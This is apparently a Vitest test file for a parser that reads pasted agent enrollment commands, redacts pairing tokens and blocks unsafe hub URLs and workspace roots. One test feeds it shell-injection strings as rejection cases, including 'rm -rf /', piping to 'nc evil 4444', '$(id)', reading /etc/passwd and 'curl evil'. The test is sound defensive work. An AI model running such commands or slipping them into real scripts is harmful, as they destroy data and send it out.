import { describe, expect, it } from "vitest";
import {
  formatFingerprintSegments,
  isForbiddenWorkspaceRoot,
  parseEnrollCommand,
  redactPairingToken,
} from "./enrollParser";

describe("enrollParser (zero-shell pure parser & [W-ENROLL-1] guards)", () => {
  it("parses standard Hub one-click copy command and redacts pairing token immediately", () => {
    const rawToken = "actrl_pair_0123456789abcdef0123456789abcdef";
    const cmd = `agent-server enroll --hub https://hydra-mac.tail1234.ts.net --token ${rawToken} --owner-pubkey ed25519:deadbeef01234567`;

    const res = parseEnrollCommand(cmd);
    expect(res.recognized).toBe(true);
    expect(res.errors).toEqual([]);
    expect(res.missingFields).toEqual([]);
    expect(res.hubUrl).toBe("https://hydra-mac.tail1234.ts.net");
    expect(res.isNonTailscaleWarning).toBe(false);
    expect(res.ownerPubkey).toBe("ed25519:deadbeef01234567");
    expect(res.pairingToken).toBe(rawToken);
    expect(res.tokenPreview).toBe("actrl_pair_••••••••");
    expect(res.sanitizedText).not.toContain(rawToken);
    expect(res.sanitizedText).toContain("actrl_pair_••••••••");
  });

  it("supports Windows .exe prefixes, PowerShell/CMD/POSIX continuations, quotes, --flag=val, and optional flags", () => {
    const cmd = [
      'PS C:\\Users\\alice> hydra-agent-server.exe enroll `',
      "  --hub='https://hub.example.com:8443/path?x=1' ^",
      "  --token=actrl_pair_win_secret_999 \\",
      '  --owner-pubkey "SHA256:abcdef1234567890"',
      '  --name "Win-Workstation"',
      '  --allowed-roots "C:\\Users\\alice\\projects,D:\\repos"',
      "  --hub-transport proxy --hub-proxy http://127.0.0.1:7890",
    ].join("\r\n");

    const res = parseEnrollCommand(cmd);
    expect(res.errors).toEqual([]);
    expect(res.hubUrl).toBe("https://hub.example.com:8443");
    expect(res.isNonTailscaleWarning).toBe(true);
    expect(res.ownerPubkey).toBe("SHA256:abcdef1234567890");
    expect(res.pairingToken).toBe("actrl_pair_win_secret_999");
    expect(res.sanitizedText).not.toContain("win_secret_999");
    expect(res.machineName).toBe("Win-Workstation");
    expect(res.allowedRoots).toEqual(["C:\\Users\\alice\\projects", "D:\\repos"]);
    expect(res.hubTransport).toBe("proxy");
    expect(res.hubProxy).toBe("http://127.0.0.1:7890");
  });

  it("parses Rootless Shared Linux commands on Linux and rejects tailscale_uds / mode-unbound flags on non-Linux ([MF-3])", () => {
    const cmd =
      "agent-server enroll --hub 'https://mac.tail1234.ts.net' --owner-pubkey 'ed25519:abcd1234' --hub-transport tailscale_uds --tailscale-socket \"/home/alice/.hydra/ts/tailscaled.sock\" --token-file -";
    const res = parseEnrollCommand(cmd, "linux");
    expect(res.recognized).toBe(true);
    expect(res.errors).toEqual([]);
    expect(res.hubUrl).toBe("https://mac.tail1234.ts.net");
    expect(res.ownerPubkey).toBe("ed25519:abcd1234");
    expect(res.hubTransport).toBe("tailscale_uds");
    expect(res.tailscaleSocket).toBe("/home/alice/.hydra/ts/tailscaled.sock");
    expect(res.missingFields).toEqual(["pairing_token"]);

    // Non-Linux hosts must reject tailscale_uds and tailscale_socket.
    for (const os of ["macos", "windows"]) {
      const blocked = parseEnrollCommand(cmd, os);
      expect(blocked.errors.length).toBeGreaterThan(0);
      expect(blocked.tailscaleSocket).toBe("");
    }

    // hub_proxy without --hub-transport proxy must be rejected, and proxy userinfo must be redacted & rejected.
    const unboundProxy = parseEnrollCommand(
      "agent-server enroll --hub https://mac.tail1234.ts.net --owner-pubkey ed25519:abc --token actrl_pair_1 --hub-proxy http://127.0.0.1:7890"
    );
    expect(unboundProxy.errors.some((e) => e.includes("--hub-proxy is only permitted"))).toBe(true);
    expect(unboundProxy.pairingToken).toBe(""); // atomic reject
    expect(unboundProxy.sanitizedText).not.toContain("actrl_pair_1");

    const credProxy = parseEnrollCommand(
      "agent-server enroll --hub https://mac.tail1234.ts.net --owner-pubkey ed25519:abc --token actrl_pair_secret1 --hub-transport proxy --hub-proxy http://alice:topsecret@127.0.0.1:7890"
    );
    expect(credProxy.errors.some((e) => e.includes("embedded credentials"))).toBe(true);
    expect(credProxy.sanitizedText).not.toContain("topsecret");
    expect(credProxy.sanitizedText).not.toContain("actrl_pair_secret1");
  });

  it("handles multi-line pastes containing fingerprint header line + command line", () => {
    const pasted = [
      "Owner key fingerprint: ed25519:abcd1234",
      "$ agent-server enroll --hub https://hub.tail1234.ts.net --token actrl_pair_abc123 --owner-pubkey ed25519:abcd1234",
    ].join("\n");
    const res = parseEnrollCommand(pasted);
    expect(res.errors).toEqual([]);
    expect(res.hubUrl).toBe("https://hub.tail1234.ts.net");
    expect(res.ownerPubkey).toBe("ed25519:abcd1234");
    expect(res.pairingToken).toBe("actrl_pair_abc123");
  });

  it("rejects non-loopback HTTP, embedded credentials, unquoted shell operators, and unclosed quotes", () => {
    // Non-loopback HTTP rejected
    const httpRes = parseEnrollCommand(
      "agent-server enroll --hub http://100.64.0.1:8080 --token actrl_pair_1 --owner-pubkey ed25519:abc"
    );
    expect(httpRes.errors.some((e) => e.includes("Non-HTTPS"))).toBe(true);
    expect(httpRes.hubUrl).toBe("");

    // Loopback HTTP allowed
    const localRes = parseEnrollCommand(
      "agent-server enroll --hub http://127.0.0.1:8080 --token actrl_pair_1 --owner-pubkey ed25519:abc"
    );
    expect(localRes.errors).toEqual([]);
    expect(localRes.hubUrl).toBe("http://127.0.0.1:8080");

    // Embedded credentials rejected
    const credRes = parseEnrollCommand(
      "agent-server enroll --hub https://user:pass@hub.tail1234.ts.net --token actrl_pair_1 --owner-pubkey ed25519:abc"
    );
    expect(credRes.errors.some((e) => e.includes("embedded credentials"))).toBe(true);

    // Unquoted shell operators (including &&, < and >) rejected AND any secret token still redacted ([MF-2]/[MF-4]/[P1-4])
    for (const malicious of [
      "agent-server enroll --hub https://hub.tail1234.ts.net --token actrl_pair_leak1; rm -rf /",
      "agent-server enroll --hub https://hub.tail1234.ts.net --token actrl_pair_shell_inj_secret_888 --owner-pubkey ed25519:abcd1234 && rm -rf /",
      "agent-server enroll --hub https://hub.tail1234.ts.net --token actrl_pair_leak2 | nc evil 4444",
      "agent-server enroll --hub https://hub.tail1234.ts.net --token $(id)",
      "agent-server enroll --hub https://hub.tail1234.ts.net --token `id`",
      "agent-server enroll --hub https://hub.tail1234.ts.net --token actrl_pair_leak3 > /tmp/pwn",
      "agent-server enroll --hub https://hub.tail1234.ts.net --token actrl_pair_leak4 < /etc/passwd",
    ]) {
      const r = parseEnrollCommand(malicious);
      expect(r.errors.length).toBeGreaterThan(0);
      expect(r.pairingToken).toBe("");
      expect(r.sanitizedText).not.toContain("leak");
      expect(r.sanitizedText).not.toContain("shell_inj_secret_888");
    }

    // Trailing non-flag malicious line must be rejected (never silently dropped) and token redacted ([MF-4]).
    const trailingEvil = parseEnrollCommand(
      "agent-server enroll --hub https://hub.tail1234.ts.net --token actrl_pair_trailsecret --owner-pubkey ed25519:abc\nrm -rf / ; curl evil"
    );
    expect(trailingEvil.errors.length).toBeGreaterThan(0);
    expect(trailingEvil.pairingToken).toBe("");
    expect(trailingEvil.sanitizedText).not.toContain("trailsecret");

    // Duplicate --token must be rejected atomically with BOTH tokens redacted ([MF-2]).
    const dupTok = parseEnrollCommand(
      "agent-server enroll --hub https://hub.tail1234.ts.net --token actrl_pair_first99 --token actrl_pair_second88 --owner-pubkey ed25519:abc"
    );
    expect(dupTok.errors.some((e) => e.includes("Duplicate --token"))).toBe(true);
    expect(dupTok.pairingToken).toBe("");
    expect(dupTok.hubUrl).toBe("");
    expect(dupTok.sanitizedText).not.toContain("first99");
    expect(dupTok.sanitizedText).not.toContain("second88");

    // Missing value before next `--flag` produces clean error (Nit 2).
    const missingVal = parseEnrollCommand(
      "agent-server enroll --hub https://hub.tail1234.ts.net --token --owner-pubkey ed25519:abc"
    );
    expect(missingVal.errors.some((e) => e.includes("--token is missing its value"))).toBe(true);

    // Unclosed quote rejected with token redacted
    const unclosed = parseEnrollCommand(
      "agent-server enroll --hub 'https://hub.tail1234.ts.net --token actrl_pair_unclosed99"
    );
    expect(unclosed.errors.some((e) => e.includes("Unclosed"))).toBe(true);
    expect(unclosed.sanitizedText).not.toContain("unclosed99");
  });

  it("blocks dangerous Unix/Windows/UNC/ADS/reserved workspace roots ([MF-1])", () => {
    for (const bad of [
      "/",
      "///",
      "/./",
      "/./.",
      "C:\\",
      "C:/",
      "C:\\.\\",
      "C:",
      "C:relative",
      "\\\\attacker\\share",
      "//attacker/share",
      "\\\\?\\C:\\Users\\alice",
      "\\\\.\\pipe\\hydra",
      "\\??\\C:\\Users\\alice",
      "/??/C:/Windows",
      "C:\\Users\\alice\\file:stream",
      "/foo:stream",
      "C:\\Users\\CON\\work",
      "C:\\Users\\alice\\CON .txt",
      "C:\\Users\\alice\\NUL.txt",
      "/Users/alice/bad.",
      "/Users/alice/bad ",
      "/Users/alice/../etc",
      "relative/dir",
    ]) {
      expect(isForbiddenWorkspaceRoot(bad), `expected forbidden: ${bad}`).toBe(true);
    }

    // Windows platform forbids driveless `/foo` paths.
    expect(isForbiddenWorkspaceRoot("/Windows", "windows")).toBe(true);
    expect(isForbiddenWorkspaceRoot("/Users/alice/projects", "windows")).toBe(true);
    expect(isForbiddenWorkspaceRoot("C:\\Users\\alice\\projects", "windows")).toBe(false);

    // Double-quoted Windows trailing backslash & UNC paths ([P2-1]).
    const winTrailing = parseEnrollCommand(
      'agent-server enroll --hub https://hub.tail1234.ts.net --token actrl_pair_1 --owner-pubkey ed25519:abc --allowed-roots "C:\\Users\\alice\\code\\"'
    );
    expect(winTrailing.errors).toEqual([]);
    expect(winTrailing.allowedRoots).toEqual(["C:\\Users\\alice\\code\\"]);

    const winDriveRoot = parseEnrollCommand(
      'agent-server enroll --hub https://hub.tail1234.ts.net --token actrl_pair_1 --owner-pubkey ed25519:abc --allowed-roots "C:\\"'
    );
    expect(winDriveRoot.errors.some((e) => e.includes("Blocked unsafe workspace root 'C:\\'"))).toBe(true);
    expect(winDriveRoot.errors.some((e) => e.includes("Unclosed"))).toBe(false);

    const winUnc = parseEnrollCommand(
      'agent-server enroll --hub https://hub.tail1234.ts.net --token actrl_pair_1 --owner-pubkey ed25519:abc --allowed-roots "\\\\server\\share"'
    );
    expect(
      winUnc.errors.some((e) => e.includes("Blocked unsafe workspace root '\\\\server\\share'"))
    ).toBe(true);

    for (const good of [
      "/Users/alice/projects",
      "C:\\Users\\alice\\projects",
      "C:\\Users\\alice\\projects\\",
      "D:/code/hydra",
    ]) {
      expect(isForbiddenWorkspaceRoot(good), `expected allowed: ${good}`).toBe(false);
    }
  });

  it("formats fingerprint segments and redacts tokens consistently", () => {
    expect(formatFingerprintSegments("ed25519:deadbeef01234567")).toEqual([
      "ed25519:",
      "dead",
      "beef",
      "0123",
      "4567",
    ]);
    expect(redactPairingToken("actrl_pair_secret123")).toBe("actrl_pair_••••••••");
    expect(redactPairingToken("hydra_pair_secret123")).toBe("hydra_pair_••••••••");
    expect(redactPairingToken("custom_token_value")).toBe("cust••••••••");
    expect(redactPairingToken("abc")).toBe("••••••••");
  });
});
